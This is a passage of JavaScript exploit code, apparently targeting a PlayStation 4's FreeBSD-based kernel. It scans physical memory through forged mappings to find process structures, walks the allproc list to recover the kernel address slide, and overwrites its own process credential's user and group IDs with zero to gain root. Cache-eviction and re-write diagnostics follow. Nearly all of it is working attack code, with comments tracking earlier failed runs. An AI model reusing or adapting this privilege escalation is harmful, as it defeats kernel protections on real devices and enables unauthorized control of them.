                var uch = p.read4(va.add32(off + P_UCRED + 4)) >>> 0;
                var ucl = p.read4(va.add32(off + P_UCRED)) >>> 0;
                var pid = p.read4(va.add32(off + P_PID)) >>> 0;
                var nxh = p.read4(va.add32(off + P_LIST + 4)) >>> 0;
                var nxl = p.read4(va.add32(off + P_LIST)) >>> 0;
                var pvh = p.read4(va.add32(off + P_PREV + 4)) >>> 0;
                var pvl = p.read4(va.add32(off + P_PREV)) >>> 0;
                var vmh = p.read4(va.add32(off + P_VMSP + 4)) >>> 0;
                var vml = p.read4(va.add32(off + P_VMSP)) >>> 0;
                return { phys: h32(pph), pid: pid,
                         ucred: hx(uch, ucl), ucred_phys: h32(ucl),
                         ucred_is_dmap: (uch === DH),
                         vmspace: hx(vmh, vml), vmspace_is_dmap: (vmh === DH),
                         next: nxh === DH ? hx(nxh, nxl) : hx(nxh, nxl),
                         next_phys: nxh === DH ? h32(nxl) : null,
                         next_null: (nxh === 0 && nxl === 0),
                         prev: hx(pvh, pvl),
                         prev_is_kernbase: (pvh === 0xffffffff),
                         prev_lo: h32(pvl),
                         p_sched_ok: true };
              }

              // Scan a mapped region for the self-reference itself: a qword
              // at physical P holding DMAP|(P + 0x108) puts a proc at
              // P - 0xA60. One read per 8 bytes for the high half, then one
              // exact compare -- the same cost pass 2 paid, with none of its
              // ambiguity. `span` may cross 64 KiB pages: the sweep's 654
              // mapped its blocks CONTIGUOUSLY, so reads flow across.
              function harvest(va, physBase, span, tag){
                var got = [];
                for (var qo5 = 0; qo5 + 8 <= span; qo5 += 8) {
                  RA.scan_reads = (RA.scan_reads || 0) + 1;
                  if ((p.read4(va.add32(qo5 + 4)) >>> 0) !== DH) continue;
                  RA.cand2 = (RA.cand2 || 0) + 1;
                  var pv5 = (physBase + qo5) >>> 0;
                  if ((p.read4(va.add32(qo5)) >>> 0)
                      !== ((pv5 + SCHED_DELTA) >>> 0)) continue;
                  var off = qo5 - P_SCHED;
                  // every read procAt makes lies in [off, qo5 + 8], and the
                  // loop already bounded qo5 + 8 <= span, so off >= 0 is the
                  // whole constraint. (PROC_TAIL does not belong here: it
                  // would reject candidates whose reads are all in range.)
                  if (off < 0) { RA.edge = (RA.edge || 0) + 1; continue; }
                  var pc = procAt(va, physBase, off);
                  if (!pc) { RA.recheck_fail = (RA.recheck_fail || 0) + 1; continue; }
                  if (RA.seen["p" + pc.phys]) continue;
                  RA.seen["p" + pc.phys] = 1;
                  pc.found_in = tag;
                  RA.procs.push(pc); got.push(pc);
                  CK("R-PROC", "struct proc at physical " + pc.phys
                     + " pid " + pc.pid + " ucred " + pc.ucred
                     + " vmspace " + pc.vmspace
                     + " next " + pc.next + " prev " + pc.prev);
                }
                return got;
              }

              function procHere(va, physBase, off){
                return procAt(va, physBase, off);
              }

              // ---------- round 1: hunt procs in the band we already hold --
              RA.MYPID = callAddr(WANT[20].addr).i32|0;
              CK("R1-PID", "our pid is " + RA.MYPID);
              var t3 = (new Date()).getTime();
              RA.scan_reads = 0; RA.cand2 = 0; RA.edge = 0; RA.recheck_fail = 0;
              // The sweep's 654 mapped 256 CONTIGUOUS blocks onto contiguous
              // VA (_descOf(n) = DESC0 + n), so the whole band is one
              // 16 MiB region and a proc that straddles a 64 KiB boundary is
              // still readable. Walk the populated pages in physical order
              // and stop as soon as a few procs are confirmed: one verified
              // proc is enough, because p_list then reaches every other.
              var PHSTOP = 4, PHMS = 25000, PHMAX = 256;
              var HUNT = POP.slice(0);
              HUNT.sort(function(a, b){ return a - b; });   // physical order
              RA.hunt_pages = HUNT.length;
              if (HUNT.length > PHMAX) HUNT = HUNT.slice(0, PHMAX);
              RA.hunt_dropped = RA.hunt_pages - HUNT.length;
              CK("R1-HUNT", "exact proc hunt over " + HUNT.length
                 + " populated pages in physical order (of " + POP.length
                 + "), 8-byte stride, stopping at " + PHSTOP
                 + " confirmed procs or " + PHMS + " ms");
              RA.hunt_timeout = false; RA.hunt_stopped_at = null;
              if (DH !== 0) {
                for (var pp = 0; pp < HUNT.length; pp++) {
                  if (RA.procs.length >= PHSTOP) {
                    RA.hunt_stopped_at = pp;
                    CK("R1-ENOUGH", "stopped after " + pp + " pages with "
                       + RA.procs.length + " confirmed procs");
                    break;
                  }
                  if (((new Date()).getTime() - t3) > PHMS) {
                    RA.hunt_timeout = true; RA.hunt_stopped_at = pp;
                    CK("R1-TIMEOUT", "proc hunt stopped after " + pp + " of "
                       + HUNT.length + " pages at " + PHMS + " ms");
                    break;
                  }
                  // let the scan run one page past the end when the next
                  // probe is the physically adjacent block, so a straddling
                  // proc is still reachable
                  var spanPP = 0x10000;
                  if (pp + 1 < HUNT.length && HUNT[pp + 1] === HUNT[pp] + 1)
                    spanPP = 0x10000 + PROC_SZ;
                  harvest(wmp.va.add32(HUNT[pp] * 0x10000),
                          _physOf(HUNT[pp]), spanPP,
                          "band:" + h32(_physOf(HUNT[pp])));
                  if ((pp & 15) === 15)
                    CK("R1-PROGRESS", "proc hunt " + (pp + 1) + "/"
                       + HUNT.length + " pages, " + RA.scan_reads
                       + " reads, " + RA.cand2 + " DMAP qwords, "
                       + RA.procs.length + " procs, "
                       + ((new Date()).getTime() - t3) + " ms");
                }
              }
              RA.r1_ms = (new Date()).getTime() - t3;
              CK("R1-DONE", "exact proc hunt: " + RA.scan_reads + " reads, "
                 + RA.cand2 + " DMAP qwords, " + RA.edge + " edge-skipped, "
                 + RA.recheck_fail + " recheck failures, in " + RA.r1_ms
                 + " ms => " + RA.procs.length + " CONFIRMED struct proc"
                 + (RA.hunt_timeout ? " (TIMED OUT)" : ""));

              // ---------- rounds 2..N: BFS over p_list ---------------------
              // every pointer we hold is a DMAP address, so its physical
              // address is just the low half. Dedupe by 64 KiB page and map
              // up to 200 pages per round: the whole process list falls out
              // in two or three rounds instead of one round per hop.
              RA.OURS = null;
              for (var qi = 0; qi < RA.procs.length; qi++)
                if (RA.procs[qi].pid === RA.MYPID) RA.OURS = RA.procs[qi];
              RA.bfs = [];
              // ---- a 16-page window cache over physical memory -----------
              // p_list is a LINEAR chain, so expanding a frontier one hop per
              // round would need one 655+654 per process. Map a 16-page
              // window around every hop instead: PROC-zone slabs are
              // multi-page and contiguous, so the neighbours usually hold the
              // next several procs and cost no extra round at all. 16
              // consecutive pages are 16 consecutive descriptors, so the
              // forge is 16 leaf + 1 lvl1 + 1 lvl2 + 1 freeB = 19 slots.
              var WINPG = 16, pagemap = {}, mapfail = 0;
              // ⛔ one-page mappings must NEVER go into pagemap: haveVA treats
              // every key there as a 16-page window base and would hand out
              // addresses up to 15 pages past a one-page mapping.
              var onepage = {};
              function haveVA(pg){
                var base = pg - (pg % WINPG);
                var e = pagemap["w" + base];
                if (e) return e.add32((pg - base) * 0x10000);
                return null;
              }
              function getVA(pg){
                var hit = haveVA(pg);
                if (hit) return hit;
                var base = pg - (pg % WINPG);
                var dl2 = [];
                for (var gq = 0; gq < WINPG; gq++)
                  dl2.push(dOf((base + gq) * 65536));
                var RW = reaim(dl2, "win" + h32(base * 65536));
                RA.bfs.push({ win: h32(base * 65536), pages: WINPG,
                              ok: !!RW.OK, err: RW.ERR || null,
                              ndesc: RW.ndesc || null,
                              kmax: RW.kmax === undefined ? null : h32(RW.kmax),
                              va: RW.va_s || null });
                if (!RW.OK) {
                  mapfail++;
                  CK("R-WIN-FAIL", "window " + h32(base * 65536) + " FAILED: "
                     + RW.ERR);
                  return null;
                }
                pagemap["w" + base] = RW.va;
                CK("R-WIN", "mapped 16 pages at physical " + h32(base * 65536)
                   + ".." + h32((base + WINPG) * 65536 - 1) + " -> " + RW.va_s
                   + " (ndesc " + RW.ndesc + ", kmax " + h32(RW.kmax)
                   + ", VA " + RA.cursor + "/" + RA.cap_blocks + ")");
                return RW.va.add32((pg - base) * 0x10000);
              }

              // ---- walk p_list from whatever round 1 found ---------------
              // Every hop's address is exact: p_list.le_next is a DMAP
              // pointer whose low half IS the next proc's physical address.
              // No scanning, ~5 reads per hop.
              var HOPMAX = 256;
              RA.walk = { hops: 0, windows: 0, halted: null };
              // ⭐ FIRE AK DEFECT: the walks used RA.seen -- the HUNT's de-dup
              // set -- as their cycle detector, so the backward walk halted on
              // hop 1 ("revisited 0x5274b68") because the hunt had already
              // logged pid 2's predecessor. A cycle is the same address twice
              // on THIS path; anything the hunt found is just a node we know
              // the fields of, not a loop. Keep them separate.
              var fwdPath = {}, bakPath = {};
              // walk FORWARD from the proc with the lowest pid that has a
              // next pointer; if the chain ends before our pid shows up, walk
              // BACKWARD from the same seed using le_prev, which points at the
              // previous entry's le_next, i.e. prev_proc + 0.
              var seed = null;
              for (var sq2 = 0; sq2 < RA.procs.length; sq2++) {
                var cq2 = RA.procs[sq2];
                if (cq2.next_phys === null) continue;
                if (!seed || cq2.pid < seed.pid) seed = cq2;
              }
              if (!seed && RA.procs.length) seed = RA.procs[0];
              RA.seed = seed ? { phys: seed.phys, pid: seed.pid } : null;
              var cur = seed;
              while (cur && RA.walk.hops < HOPMAX && !RA.OURS) {
                RA.walk.hops++;
                if (cur.next_phys === null) {
                  RA.walk.halted = "reached the end of allproc after "
                                 + RA.walk.hops + " hops";
                  break;
                }
                var nph = parseInt(cur.next_phys, 16) >>> 0;
                var npg = (nph / 65536) | 0, noff = nph - npg * 65536;
                // a 16-page window is VA-CONTIGUOUS, so a proc that crosses a
                // 64 KiB boundary is still readable when the page after it is
                // inside the same window. Only halt when it is not.
                // procAt reads up to off + P_SCHED + 8 = off + 0xA68
                var straddle = (noff + P_SCHED + 8) > 0x10000;
                if (straddle && (npg % WINPG) === (WINPG - 1)) {
                  RA.walk.halted = "proc at " + h32(nph) + " crosses the end "
                                 + "of its 16-page window";
                  break;
                }
                var nva = getVA(npg);
                if (nva && straddle) {
                  // make sure the following page really is mapped next to it
                  if (!haveVA(npg + 1)) {
                    RA.walk.halted = "proc at " + h32(nph) + " needs page "
                                   + h32((npg + 1) * 65536) + " too";
                    break;
                  }
                }
                if (!nva) { RA.walk.halted = "could not map page "
                            + h32(npg * 65536); break; }
                var np = procHere(nva, npg * 65536, noff);
                if (!np) {
                  RA.walk.halted = "le_next " + h32(nph) + " did not verify "
                                 + "as a struct proc";
                  break;
                }
                if (fwdPath["p" + np.phys]) {
                  RA.walk.halted = "the forward path revisited " + np.phys
                                 + " -- real cycle, stopping";
                  break;
                }
                fwdPath["p" + np.phys] = 1;
                if (!RA.seen["p" + np.phys]) {
                  RA.seen["p" + np.phys] = 1;
                  np.found_in = "walk";
                  RA.procs.push(np);
                  CK("R-WALK", "hop " + RA.walk.hops + ": pid " + np.pid
                     + " at " + np.phys + " ucred " + np.ucred
                     + " next " + np.next);
                }
                if (np.pid === RA.MYPID) RA.OURS = np;
                cur = np;
              }
              // ---- and backward along le_prev -------------------------
              // le_prev points at &prev->p_list.le_next, and p_list is at
              // proc+0, so the previous proc IS that address. The head's
              // le_prev points at &allproc instead, which is a KERNBASE
              // address -- and that is exactly how the slide falls out.
              RA.back = { hops: 0, halted: null, allproc: null };
              var bcur = seed;
              // ⭐ do NOT stop at our own pid: the head's le_prev is &allproc,
              // and that is the one exact source of this boot's text slide.
              // Reserve 3 windows so the ucred round below always has VA.
              var VARESERVE = WINPG * 3;
              while (bcur && RA.back.hops < HOPMAX) {
                if ((RA.cursor + WINPG + VARESERVE) > RA.cap_blocks) {
                  RA.back.halted = "stopped to reserve W VA for the ucred "
                                 + "round (cursor " + RA.cursor + "/"
                                 + RA.cap_blocks + ")";
                  break;
                }
                RA.back.hops++;
                if (bcur.prev_is_kernbase) {
                  RA.back.allproc = bcur.prev;
                  RA.back.halted = "reached &allproc at " + bcur.prev
                                 + " after " + RA.back.hops + " hops";
                  CK("R-HEAD", "list head is pid " + bcur.pid + " at "
                     + bcur.phys + "; its le_prev is " + bcur.prev
                     + " => &allproc");
                  break;
                }
                var bph = parseInt(bcur.prev_lo, 16) >>> 0;
                var bpg = (bph / 65536) | 0, boff = bph - bpg * 65536;
                var bstr = (boff + P_SCHED + 8) > 0x10000;
                if (bstr && (bpg % WINPG) === (WINPG - 1)) {
                  RA.back.halted = "proc at " + h32(bph) + " crosses the end "
                                 + "of its 16-page window"; break; }
                var bva = haveVA(bpg) || getVA(bpg);
                if (!bva) { RA.back.halted = "could not map "
                            + h32(bpg * 65536); break; }
                if (bstr && !haveVA(bpg + 1)) {
                  RA.back.halted = "proc at " + h32(bph) + " needs page "
                                 + h32((bpg + 1) * 65536) + " too"; break; }
                var bp = procHere(bva, bpg * 65536, boff);
                if (!bp) { RA.back.halted = "le_prev " + h32(bph)
                           + " did not verify as a struct proc"; break; }
                if (bakPath["p" + bp.phys]) {
                  RA.back.halted = "the backward path revisited " + bp.phys
                                 + " -- real cycle, stopping"; break; }
                bakPath["p" + bp.phys] = 1;
                if (!RA.seen["p" + bp.phys]) {
                  RA.seen["p" + bp.phys] = 1;
                  bp.found_in = "back";
                  RA.procs.push(bp);
                }
                RA.back.pids = RA.back.pids || [];
                RA.back.pids.push(bp.pid);
                if (RA.back.hops <= 8 || (RA.back.hops % 8) === 0
                    || bp.pid === RA.MYPID)
                  CK("R-BACK", "back hop " + RA.back.hops + ": pid " + bp.pid
                     + " at " + bp.phys + " ucred " + bp.ucred
                     + " prev " + bp.prev
                     + " (VA " + RA.cursor + "/" + RA.cap_blocks + ")");
                if (bp.pid === RA.MYPID) RA.OURS = bp;
                bcur = bp;
              }
              if (RA.back.pids && RA.back.pids.length)
                CK("R-BACK-PIDS", "backward pid chain from the seed toward the "
                   + "head: " + RA.back.pids.join(" "));
              CK("R-BACK-DONE", RA.back.hops + " backward hops"
                 + (RA.back.allproc ? ("; &allproc = " + RA.back.allproc) : "")
                 + (RA.back.halted ? ("; " + RA.back.halted) : ""));
              RA.walk.windows = _ncnt(pagemap);
              RA.walk.mapfail = mapfail;
              if (!RA.OURS)
                for (var oq2 = 0; oq2 < RA.procs.length; oq2++)
                  if (RA.procs[oq2].pid === RA.MYPID) RA.OURS = RA.procs[oq2];
              if (RA.OURS) {
                RA.ucred_sharers = [];
                for (var us = 0; us < RA.procs.length; us++)
                  if (RA.procs[us].phys !== RA.OURS.phys
                      && RA.procs[us].ucred === RA.OURS.ucred)
                    RA.ucred_sharers.push(RA.procs[us].pid);
                CK("R-UCRED-SHARE", "our ucred " + RA.OURS.ucred
                   + " is shared with " + RA.ucred_sharers.length
                   + " other known proc(s)"
                   + (RA.ucred_sharers.length
                      ? (": pid " + RA.ucred_sharers.join(" ")) : ""));
              }
              CK("R-WALK-DONE", RA.walk.hops + " hops, " + RA.walk.windows
                 + " 16-page windows, " + RA.procs.length + " procs known, "
                 + "ours " + (RA.OURS ? ("FOUND pid " + RA.OURS.pid + " at "
                 + RA.OURS.phys) : "NOT FOUND")
                 + (RA.walk.halted ? ("; halted: " + RA.walk.halted) : ""));

              // ---------- the live slide, from &allproc -------------------
              // le_prev of the list head points at &allproc.lh_first, and
              // allproc is linked at 0xffffffff83d28538 (procinit,
              // sub_FFFFFFFF8220E2C0: sx_init(&allproc_lock,"allproc") then
              // LIST_INIT(&allproc) -> qword_FFFFFFFF83D28538). So the head
              // proc hands us the kernel text slide exactly, with no search.
              RA.ALLPROC_LINK = "0xffffffff83d28538";
              RA.slide = null;
              // ⛔ Fire AJ derived this from IS_LIST_HEAD, which only
              // tested that le_prev's high half was 0xffffffff -- true of any
              // KERNBASE pointer, so seven different candidates all claimed
              // to be the head and the slide it produced (0x589e49b8) was not
              // even 2 MiB aligned. Only a proc the WALK reached backward to
              // the end of the chain is the head.
              for (var sq = 0; sq < RA.procs.length; sq++) {
                if (!RA.procs[sq].prev_is_kernbase) continue;
                if (RA.back.allproc !== RA.procs[sq].prev) continue;
                var apl = parseInt(RA.procs[sq].prev.slice(-8), 16) >>> 0;
                var sl = (apl - 0x83d28538) >>> 0;
                RA.slide = { allproc_runtime: RA.procs[sq].prev,
                             expected_if_slide_58A00000:
                               hx(0xffffffff, (0x83d28538 + 0x58A00000) >>> 0),
                             allproc_link: RA.ALLPROC_LINK,
                             slide: h32(sl),
                             text_base: hx(0xffffffff, (0x82200000 + sl) >>> 0),
                             aligned_2mib: (sl & 0x1fffff) === 0,
                             from_pid: RA.procs[sq].pid };
                RA.slide.globals = {
                  allproc:  hx(0xffffffff, (0x83d28538 + sl) >>> 0),
                  proc0:    hx(0xffffffff, (0x83d2a308 + sl) >>> 0),
                  vmspace0: hx(0xffffffff, (0x83d2ae70 + sl) >>> 0),
                  prison0:  hx(0xffffffff, (0x83c5c110 + sl) >>> 0),
                  text_end: hx(0xffffffff, (0x829707d4 + sl) >>> 0) };
                CK("R-GLOBALS", "slide " + h32(sl) + " => proc0 "
                   + RA.slide.globals.proc0 + " vmspace0 "
                   + RA.slide.globals.vmspace0 + " prison0 "
                   + RA.slide.globals.prison0
                   + " (all four are xrefd together by proc0_init "
                   + "sub_FFFFFFFF822485D0 at those exact link addresses)");
                CK("R-SLIDE", "&allproc runtime " + RA.procs[sq].prev
                   + " link " + RA.ALLPROC_LINK + " => SLIDE " + h32(sl)
                   + ", text base " + RA.slide.text_base
                   + ", 2 MiB aligned " + RA.slide.aligned_2mib);
                break;
              }

              // ---------- the ucred, verified five ways, then uid 0 -------
              RA.ROOT = { attempted: false, WROTE: false };
              if (RA.OURS) {
                var upg = (parseInt(RA.OURS.ucred_phys, 16) >>> 0);
                var ubase = ((upg / 65536) | 0) * 65536;
                var uoff = (upg - ubase) >>> 0;
                var upgN = (ubase / 65536) | 0;
                var uhit = haveVA(upgN);
                var UR = uhit ? { OK: true, va: uhit, va_s: hx(uhit.hi, uhit.lo),
                                  tag: "ucred(cached)" }
                              : reaim([dOf(ubase)], "ucred");
                RA.ROOT.round = { ok: !!UR.OK, err: UR.ERR || null,
                                  va: UR.va_s || null,
                                  ucred_phys: h32(upg), page: h32(ubase),
                                  off_in_page: h32(uoff) };
                CK("R-UCRED-MAP", "our ucred physical " + h32(upg)
                   + " -> page " + h32(ubase) + " + " + h32(uoff) + "; "
                   + (UR.OK ? ("mapped at " + UR.va_s) : ("FAILED " + UR.ERR)));
                if (UR.OK && (uoff + 0x80) <= 0x10000) {
                  var uva = UR.va.add32(uoff);
                  p.read4(uva);                        // stale on read 1
                  var cx2 = dws(uva, 32);
                  RA.ROOT.before = cx2;
                  RA.ROOT.cr_ref = cx2[0]; RA.ROOT.cr_uid = cx2[1];
                  RA.ROOT.cr_ruid = cx2[2]; RA.ROOT.cr_svuid = cx2[3];
                  RA.ROOT.cr_ngroups = cx2[4]; RA.ROOT.cr_rgid = cx2[5];
                  RA.ROOT.cr_svgid = cx2[6];
                  RA.ROOT.authid = cx2[23] + ":" + cx2[22];
                  RA.ROOT.at_0x60 = cx2[24];
                  // five independent confirmations before a single kernel
                  // write: the authid pair measured on this box, uid/ruid/
                  // svuid all 1, cred+0x60 == 0x60, and the address itself
                  // came out of OUR proc's p_ucred with a matching pid.
                  var DHS = h32(DH);
                  RA.ROOT.g_authid = (cx2[22] === "0x10000011")
                                  && (cx2[23] === "0x38000000");
                  // ⚠ a previous fire may already have set us to uid 0, in
                  // which case 1,1,1 is the wrong expectation and the gate
                  // would refuse the very cred it just fixed.
                  var allOne  = (cx2[1] === "0x1") && (cx2[2] === "0x1")
                             && (cx2[3] === "0x1");
                  var allZero = (cx2[1] === "0x0") && (cx2[2] === "0x0")
                             && (cx2[3] === "0x0");
                  RA.ROOT.already_root = allZero;
                  RA.ROOT.g_uid = allOne || allZero;
                  // ⛔ fire AL refused the write on `cx2[24] === "0x60"`, a
                  // constant from another context. Measured live here it is
                  // 0x0 (qword 0x20000380_00000000). Replaced by STRUCTURAL
                  // tests against quantities this boot produced.
                  RA.ROOT.at_0x64  = cx2[25];
                  RA.ROOT.at_0x68  = cx2[26] + ":" + cx2[27];
                  RA.ROOT.g_ids = (cx2[4] === "0x1") && (cx2[7] === "0x0")
                   && ((allOne  && cx2[5] === "0x1" && cx2[6] === "0x1")
                    || (allZero && cx2[5] === "0x0" && cx2[6] === "0x0"));
                  RA.ROOT.g_ptrs   = (cx2[9]  === DHS)          // cr_uidinfo
                                  && (cx2[11] === DHS)          // cr_ruidinfo
                                  && (cx2[13] === "0xffffffff") // cr_prison
                                  && (cx2[15] === DHS);         // cr_loginclass
                  RA.ROOT.g_zero   = (cx2[16] === "0x0") && (cx2[17] === "0x0")
                                  && (cx2[18] === "0x0") && (cx2[19] === "0x0")
                                  && (cx2[20] === "0x0") && (cx2[21] === "0x0");
                  RA.ROOT.g_pid    = (RA.OURS.pid === RA.MYPID);
                  RA.ROOT.g_ref    = (parseInt(cx2[0], 16) > 0)
                                  && (parseInt(cx2[0], 16) < 0x10000);
                  RA.ROOT.g_solo   = !(RA.ucred_sharers
                                       && RA.ucred_sharers.length);
                  RA.ROOT.GATES = RA.ROOT.g_authid && RA.ROOT.g_uid
                               && RA.ROOT.g_ids  && RA.ROOT.g_ptrs
                               && RA.ROOT.g_zero && RA.ROOT.g_pid
                               && RA.ROOT.g_ref  && RA.ROOT.g_solo;
                  CK("R-UCRED", "cr_ref " + cx2[0] + " uid " + cx2[1]
                     + " ruid " + cx2[2] + " svuid " + cx2[3]
                     + " ngroups " + cx2[4] + " rgid " + cx2[5]
                     + " svgid " + cx2[6] + " authid " + RA.ROOT.authid
                     + " +0x60 " + cx2[24]);
                  CK("R-GATES", "authid " + RA.ROOT.g_authid
                     + " uid111 " + RA.ROOT.g_uid
                     + " ids111 " + RA.ROOT.g_ids
                     + " ptrs " + RA.ROOT.g_ptrs
                     + " zero " + RA.ROOT.g_zero
                     + " pid " + RA.ROOT.g_pid
                     + " ref " + RA.ROOT.g_ref
                     + " solo " + RA.ROOT.g_solo
                     + " => WRITE " + RA.ROOT.GATES
                     + "  [cred+0x60 " + cx2[24] + " +0x64 " + cx2[25]
                     + " +0x68 " + cx2[26] + " +0x6c " + cx2[27] + "]");
                  if (RA.ROOT.GATES) {
                    RA.ROOT.attempted = true;
                    RA.ROOT.uid_before = callAddr(WANT[24].addr).i32|0;
                    p.write4(uva.add32(0x04), 0);      // cr_uid
                    p.write4(uva.add32(0x08), 0);      // cr_ruid
                    p.write4(uva.add32(0x0c), 0);      // cr_svuid
                    p.write4(uva.add32(0x14), 0);      // cr_rgid
                    p.write4(uva.add32(0x18), 0);      // cr_svgid
                    p.read4(uva.add32(0x800));
                    RA.ROOT.after = dws(uva, 32);
                    RA.ROOT.WROTE = (RA.ROOT.after[1] === "0x0")
                                 && (RA.ROOT.after[2] === "0x0")
                                 && (RA.ROOT.after[3] === "0x0");
                    RA.ROOT.uid_after = callAddr(WANT[24].addr).i32|0;
                    RA.ROOT.ROOT = (RA.ROOT.uid_after === 0);
                    // the next stage needs p_fd (fd_rdir/fd_jdir) and
                    // p_vmspace; read them now while the window is cached.
                    var opg = (parseInt(RA.OURS.phys, 16) >>> 0);
                    var opb = ((opg / 65536) | 0);
                    var ova = haveVA(opb);
                    if (ova) {
                      var ooff = opg - opb * 65536;
                      RA.ROOT.proc_head = dws(ova.add32(ooff), 28);
                      RA.ROOT.p_fd = hx(
                        p.read4(ova.add32(ooff + 0x4c)) >>> 0,
                        p.read4(ova.add32(ooff + 0x48)) >>> 0);
                      CK("R-PROC-HEAD", "our proc " + RA.OURS.phys
                         + " p_ucred " + RA.OURS.ucred + " p_fd "
                         + RA.ROOT.p_fd + " p_vmspace " + RA.OURS.vmspace);
                    }
                    CK("R-ROOT", "uid before " + RA.ROOT.uid_before
                       + " -> ucred now uid " + RA.ROOT.after[1] + " ruid "
                       + RA.ROOT.after[2] + " svuid " + RA.ROOT.after[3]
                       + " -- getuid() returns " + RA.ROOT.uid_after
                       + "  ROOT=" + RA.ROOT.ROOT);

                    // ============ DIAGNOSTIC APPENDIX ===================
                    RA.DX = {};

                    // ---- 0. the CACHE test (H3) ---------------------------
                    // PS4 Jaguar has 32 KiB L1D and 2 MiB L2 per cluster and
                    // no L3, so streaming 8 MiB of our own write-back memory
                    // evicts every line, our cred's included. Then ask the
                    // kernel again. A flip to 0 means our write was in DRAM
                    // all along and a stale clean line was answering.
                    RA.DX.cache = { uid_immediate: RA.ROOT.uid_after };
                    try {
                      var EVB = alloc(8 * 1024 * 1024);
                      var ev8 = EVB.u8, evs = 0;
                      for (var ei = 0; ei < ev8.length; ei += 64) evs += ev8[ei];
                      for (var ej = 0; ej < ev8.length; ej += 64) ev8[ej] = 1;
                      RA.DX.cache.evict_bytes = ev8.length;
                      RA.DX.cache.evict_sum = evs;
                      RA.DX.cache.uid_after_evict =
                        callAddr(WANT[24].addr).i32|0;
                      RA.DX.cache.dump_after_evict = dws(uva, 8);
                      RA.DX.cache.FLIPPED =
                        (RA.DX.cache.uid_after_evict === 0);
                      CK("DX-CACHE", "streamed " + (ev8.length >> 20)
                         + " MiB of our own WB memory to evict L1/L2, then "
                         + "getuid() returns " + RA.DX.cache.uid_after_evict
                         + " (was " + RA.DX.cache.uid_immediate
                         + "); our mapping now reads uid "
                         + RA.DX.cache.dump_after_evict[1] + " ruid "
                         + RA.DX.cache.dump_after_evict[2]
                         + "  FLIPPED=" + RA.DX.cache.FLIPPED);
                    } catch (evE) {
                      RA.DX.cache.err = "" + evE;
                      CK("DX-CACHE", "eviction sweep threw: " + evE);
                    }

                    // ---- 0b. re-write, then evict, then ask ---------------
                    // If the first write lost a race with a dirty writeback,
                    // writing again AFTER the eviction leaves no dirty line to
                    // clobber it. This is the same five dwords, nothing new.
                    RA.DX.rewrite = {};
                    p.write4(uva.add32(0x04), 0);
                    p.write4(uva.add32(0x08), 0);
                    p.write4(uva.add32(0x0c), 0);
                    p.write4(uva.add32(0x14), 0);
                    p.write4(uva.add32(0x18), 0);
                    p.read4(uva.add32(0x800));
                    RA.DX.rewrite.dump = dws(uva, 8);
                    RA.DX.rewrite.uid = callAddr(WANT[24].addr).i32|0;
                    RA.DX.rewrite.ROOT = (RA.DX.rewrite.uid === 0);
                    CK("DX-REWRITE", "wrote the five dwords again after the "
                       + "eviction: our mapping reads uid "
                       + RA.DX.rewrite.dump[1] + " ruid "
                       + RA.DX.rewrite.dump[2] + " svuid "
                       + RA.DX.rewrite.dump[3] + " -- getuid() returns "
                       + RA.DX.rewrite.uid + "  ROOT=" + RA.DX.rewrite.ROOT);

                    // ---- 1. a SECOND mapping of the same physical page ----
                    // reaim always advances RA.cursor, so this is a brand new
                    // VA with freshly installed PTEs, not the one we wrote to.
                    var V2 = reaim([dOf(ubase)], "verify2");
                    RA.DX.second = { ok: !!V2.OK, err: V2.ERR || null,
                                     va: V2.va_s || null };
                    if (V2.OK) {
                      var u2 = V2.va.add32(uoff);
                      p.read4(V2.va.add32(0x800));
                      var d2 = dws(u2, 32);
                      RA.DX.second.dump = d2;
                      RA.DX.second.uid = d2[1];
                      RA.DX.second.ruid = d2[2];
                      RA.DX.second.svuid = d2[3];
                      RA.DX.second.authid = d2[23] + ":" + d2[22];
                      RA.DX.second.is_our_cred = (d2[22] === "0x10000011")
                                              && (d2[23] === "0x38000000");
                      RA.DX.SHARED = (d2[1] === "0x0") && (d2[2] === "0x0");
                      CK("DX-SECOND", "second mapping of physical "
                         + h32(ubase) + " at " + V2.va_s + ": uid " + d2[1]
                         + " ruid " + d2[2] + " svuid " + d2[3]
                         + " cr_ref " + d2[0] + " authid "
                         + RA.DX.second.authid
                         + "  => the write " + (RA.DX.SHARED
                              ? "REACHED DRAM (H2: the kernel reads another cred)"
                              : "NEVER LEFT OUR VIEW (H1: the page was privatised)"));
                    } else {
                      CK("DX-SECOND", "could not create a second mapping: "
                         + V2.ERR);
                    }

                    // ---- 2. coherency control, on OUR OWN cred only -------
                    // cr_pspare[0] at cred+0x40 measured 0x0 and stock
                    // FreeBSD never interprets cr_pspare. Write a magic
                    // through mapping 1, read it through mapping 2, restore 0.
                    // ⛔ NOT a sweep page: PROBES holds FORGED descriptors
                    // that resolve into kernel heap.
                    RA.DX.ctl = { skipped: true };
                    if (V2.OK && (uoff + 0x80) <= 0x10000) {
                      var MAG = 0x5eed1234 >>> 0;
                      var u2b = V2.va.add32(uoff);
                      RA.DX.ctl = { skipped: false, phys: h32(upg),
                                    field: "cr_pspare[0] (cred+0x40)",
                                    va1: UR.va_s, va2: V2.va_s };
                      p.read4(V2.va.add32(0x800));
                      RA.DX.ctl.before2 = h32(p.read4(u2b.add32(0x40)) >>> 0);
                      if (RA.DX.ctl.before2 !== "0x0") {
                        RA.DX.ctl.skipped = true;
                        RA.DX.ctl.why = "cr_pspare[0] is not zero any more ("
                                      + RA.DX.ctl.before2 + ") -- not touching it";
                        CK("DX-CONTROL", RA.DX.ctl.why);
                      } else {
                        p.write4(uva.add32(0x40), MAG);
                        p.read4(uva.add32(0x800));
                        RA.DX.ctl.read1 = h32(p.read4(uva.add32(0x40)) >>> 0);
                        p.read4(V2.va.add32(0x800));
                        RA.DX.ctl.read2 = h32(p.read4(u2b.add32(0x40)) >>> 0);
                        RA.DX.ctl.COHERENT = (RA.DX.ctl.read2 === h32(MAG));
                        // restore, then prove the restore is visible too
                        p.write4(uva.add32(0x40), 0);
                        p.read4(uva.add32(0x800));
                        p.read4(V2.va.add32(0x800));
                        RA.DX.ctl.restored1 = h32(p.read4(uva.add32(0x40)) >>> 0);
                        RA.DX.ctl.restored2 = h32(p.read4(u2b.add32(0x40)) >>> 0);
                        CK("DX-CONTROL", "cred+0x40 on physical " + h32(upg)
                           + ": wrote " + h32(MAG) + " via " + UR.va_s
                           + " -> same VA reads " + RA.DX.ctl.read1
                           + ", the SECOND mapping " + V2.va_s + " reads "
                           + RA.DX.ctl.read2 + "  COHERENT="
                           + RA.DX.ctl.COHERENT
                           + " ; restored to " + RA.DX.ctl.restored1 + "/"
                           + RA.DX.ctl.restored2);
                      }
                    }

